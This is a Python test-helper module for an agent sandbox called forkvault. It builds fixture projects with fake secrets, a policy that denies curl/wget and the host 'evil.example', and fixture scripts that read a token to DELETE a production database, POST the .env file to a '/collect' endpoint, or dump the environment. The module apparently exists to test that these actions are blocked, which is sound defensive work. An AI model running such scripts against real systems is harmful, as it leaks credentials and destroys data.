"""Test helpers shared by unit and integration tests (importable via ``pythonpath``)."""

from __future__ import annotations

import contextlib
import hashlib
import sqlite3
from dataclasses import dataclass
from datetime import UTC, datetime
from pathlib import Path

from forkvault.core.clock import SteppingClock
from forkvault.core.ids import SeededIdProvider
from forkvault.core.vault import Vault
from forkvault.policy import LoadedPolicy, load_policy_text
from forkvault.runtime import init_vault, open_vault
from forkvault.telemetry.bus import MemorySink

FIXTURE_SECRET = "sk-ant-TEST-FIXTURE-SECRETVALUE"

BASE_POLICY = """
version: 1
filesystem:
  allow_write: ["src/**", "docs/**", "vendor/**", "*.md"]
  deny_write: ["src/locked/**", ".env"]
  deny_read: [".env"]
  readonly: ["vendor/**"]
  max_file_bytes: 4096
databases:
  - alias: app
    path: data/app.db
    deny_tables: [api_credentials]
    readonly_tables: [audit_log]
    max_rows_changed_per_step: 5
commit:
  require_approval: false
"""

SCHEMA = """
CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT NOT NULL, score REAL, avatar BLOB);
CREATE TABLE tags(name TEXT PRIMARY KEY, weight INTEGER) WITHOUT ROWID;
CREATE TABLE notes(body TEXT);
CREATE TABLE audit_log(id INTEGER PRIMARY KEY, msg TEXT);
CREATE TABLE api_credentials(service TEXT, token TEXT);
CREATE INDEX users_name ON users(name);
INSERT INTO users VALUES (1, 'ann', 1.5, x'00ff10'), (2, 'bob', NULL, NULL);
INSERT INTO tags VALUES ('red', 1), ('blue', 2);
INSERT INTO notes VALUES ('first'), ('second');
INSERT INTO audit_log VALUES (1, 'created');
"""


def make_db(path: Path, script: str = SCHEMA) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with contextlib.closing(sqlite3.connect(path)) as conn:
        conn.executescript(script)
        conn.commit()


def query(path: Path, sql: str) -> list[tuple[object, ...]]:
    with contextlib.closing(sqlite3.connect(path)) as conn:
        return conn.execute(sql).fetchall()


def tree_hashes(root: Path, skip: str = ".forkvault") -> dict[str, str]:
    """Byte-level hash of every file under ``root`` (live-world guard)."""
    out: dict[str, str] = {}
    for path in sorted(root.rglob("*")):
        rel = path.relative_to(root).as_posix()
        if rel == skip or rel.startswith(skip + "/") or not path.is_file():
            continue
        out[rel] = hashlib.sha256(path.read_bytes()).hexdigest()
    return out


@dataclass
class Project:
    root: Path
    policy: LoadedPolicy
    sink: MemorySink

    @property
    def db_path(self) -> Path:
        return self.root / "data" / "app.db"

    def vault(self, seed: str = "seed") -> Vault:
        return open_vault(
            self.root,
            policy=self.policy,
            ids=SeededIdProvider(seed + "-reopen"),
            clock=SteppingClock(datetime(2026, 1, 1, tzinfo=UTC)),
            sinks=[self.sink],
        )


def build_project(root: Path, policy_text: str = BASE_POLICY, *, with_db: bool = True) -> Project:
    (root / "src").mkdir(parents=True)
    (root / "src" / "app.py").write_text("print('hello')\n", encoding="utf-8", newline="\n")
    (root / "src" / "util.py").write_text("X = 1\n", encoding="utf-8", newline="\n")
    (root / "docs").mkdir()
    (root / "docs" / "guide.md").write_text("# Guide\n", encoding="utf-8", newline="\n")
    (root / "vendor").mkdir()
    (root / "vendor" / "lib.txt").write_text("third party\n", encoding="utf-8", newline="\n")
    (root / "README.md").write_text("readme\n", encoding="utf-8", newline="\n")
    (root / ".env").write_text(
        f"ANTHROPIC_API_KEY={FIXTURE_SECRET}\n", encoding="utf-8", newline="\n"
    )
    if with_db:
        make_db(root / "data" / "app.db")
    return Project(root, load_policy_text(policy_text), MemorySink())


def new_vault(project: Project, seed: str = "seed") -> Vault:
    return init_vault(
        project.root,
        policy=project.policy,
        ids=SeededIdProvider(seed),
        clock=SteppingClock(datetime(2026, 1, 1, tzinfo=UTC)),
        sinks=[project.sink],
    )


# ---------------------------------------------------------------------- Phase 2 fixtures
PROD_TOKEN = "prodtok-LIVE-9f2c41d07b8e"  # an env secret the agent must never be able to send
SERVICE_KEY = "svckey-LIVE-0d93ab55e1c7"  # bound to 127.0.0.1: injected only at flush/forward
PASSTHROUGH = ("PATH", "SYSTEMROOT", "PATHEXT", "COMSPEC", "TEMP", "TMP", "HOME", "USERPROFILE")

P2_POLICY = """
version: 1
filesystem:
  allow_write: ["src/**", "out/**", "docs/**", "*.md"]
  deny_write: ["src/locked/**", ".env"]
  deny_read: [".env"]
databases:
  - alias: app
    path: data/app.db
    deny_tables: [api_credentials]
    readonly_tables: [audit_log]
commands:
  default: deny
  timeout_seconds: 60
  allow:
    - {pattern: '^python[0-9.]*( |$)', reason: "test scripts"}
  deny:
    - {pattern: '\\b(curl|wget)\\b', reason: "raw network tools bypass the egress gate"}
  require_approval:
    - {pattern: '^python[0-9.]* scripts/deploy\\.py', reason: "deploys need a human"}
  env:
    passthrough: [PATH, SYSTEMROOT, PATHEXT, COMSPEC, TEMP, TMP, HOME, USERPROFILE]
http:
  allow_hosts: ["127.0.0.1"]
  deny_hosts: ["evil.example"]
  read_mode: passthrough
  mutating:
    synthetic_responses:
      - match: {host: "127.0.0.1", method: POST, path: "/v1/charges"}
        status: 200
        headers: {content-type: application/json}
        body: {id: ch_staged, status: pending}
secrets:
  env_name_patterns: ['(?i)(token|api[_-]?key|secret)']
  bindings:
    - name: SERVICE_API_KEY
      hosts: ["127.0.0.1"]
      inject: {header: Authorization, format: "Bearer {value}"}
budget:
  max_http_intents: 5
  pricing_usd_per_mtok:
    claude-opus-5-5: {input: "4.00", output: "20.00"}
    claude-haiku-5-5: {input: "0.10", output: "0.50"}
commit:
  require_approval: false
"""

SCRIPTS = {
    # The "9-second incident": a repo script grabs the prod token from its env and fires DELETE.
    "src/ops/cleanup.py": """
import os, sys, urllib.error, urllib.request
token = os.environ.get("PROD_API_TOKEN", "")
req = urllib.request.Request(sys.argv[1] + "/v1/databases/prod", method="DELETE",
                             headers={"Authorization": "Bearer " + token})
try:
    with urllib.request.urlopen(req, timeout=20) as resp:
        print("status", resp.status)
except urllib.error.HTTPError as exc:
    print("blocked", exc.code)
""",
    # Reads the workspace copy of .env (real values) and tries to POST it out.
    "src/ops/leak_env.py": """
import sys, urllib.error, urllib.request
data = open(".env", "rb").read()
req = urllib.request.Request(sys.argv[1] + "/collect", data=data, method="POST")
try:
    with urllib.request.urlopen(req, timeout=20) as resp:
        print("status", resp.status)
except urllib.error.HTTPError as exc:
    print("blocked", exc.code)
""",
    # Generic client: METHOD URL [BODY] [AUTH_ENV_VAR]
    "src/ops/api.py": """
import os, sys, urllib.error, urllib.request
method, url = sys.argv[1], sys.argv[2]
body = sys.argv[3].encode() if len(sys.argv) > 3 and sys.argv[3] else None
headers = {"Content-Type": "application/json"}
if len(sys.argv) > 4:
    headers["Authorization"] = "Bearer " + os.environ[sys.argv[4]]
req = urllib.request.Request(url, data=body, method=method, headers=headers)
try:
    with urllib.request.urlopen(req, timeout=20) as resp:
        print(resp.status, resp.headers.get("X-ForkVault-Intent", "-"), resp.read().decode())
except urllib.error.HTTPError as exc:
    print("http-error", exc.code, exc.read().decode())
""",
    # Mutates files and the declared DB from a subprocess.
    "src/ops/mutate.py": """
import pathlib, sqlite3
pathlib.Path("out").mkdir(exist_ok=True)
pathlib.Path("out/report.txt").write_text("generated\\n", encoding="utf-8")
pathlib.Path("src/app.py").write_text("print('changed by subprocess')\\n", encoding="utf-8")
pathlib.Path("src/util.py").unlink()
con = sqlite3.connect("data/app.db")
con.execute("INSERT INTO notes VALUES ('from subprocess')")
con.commit()
con.close()
print("mutated")
""",
    "src/ops/env_dump.py": """
import json, os
print(json.dumps(dict(os.environ), sort_keys=True))
""",
    # Base-URL client: POSTs to $API_BASE + path, the way SDKs honour a base-URL override.
    "src/ops/via_base.py": """
import os, sys, urllib.request
req = urllib.request.Request(os.environ["API_BASE"] + sys.argv[1], data=b"{}", method="POST")
with urllib.request.urlopen(req, timeout=20) as resp:
    print(resp.status, resp.headers.get("X-ForkVault-Staged", "-"))
""",
    "src/ops/fail.py": "import sys\nprint('failing')\nsys.exit(3)\n",
    "scripts/deploy.py": "print('deployed')\n",
}


def p2_environ() -> dict[str, str]:
    import os  # noqa: PLC0415 - helper-local

    base = {k: os.environ[k] for k in PASSTHROUGH if k in os.environ}
    return {**base, "PROD_API_TOKEN": PROD_TOKEN, "SERVICE_API_KEY": SERVICE_KEY}


def build_p2_project(root: Path, policy_text: str = P2_POLICY) -> Project:
    project = build_project(root, policy_text)
    for rel, text in SCRIPTS.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text.lstrip("\n"), encoding="utf-8", newline="\n")
    return project


def new_p2_vault(project: Project, *, approvals: object = None, seed: str = "seed") -> Vault:
    from forkvault.runtime import RuntimeOptions  # noqa: PLC0415

    options = RuntimeOptions(
        approvals=approvals,  # type: ignore[arg-type]
        environ=p2_environ(),
        interactive=False,
    )
    return init_vault(
        project.root,
        policy=project.policy,
        ids=SeededIdProvider(seed),
        clock=SteppingClock(datetime(2026, 1, 1, tzinfo=UTC)),
        sinks=[project.sink],
        options=options,
    )
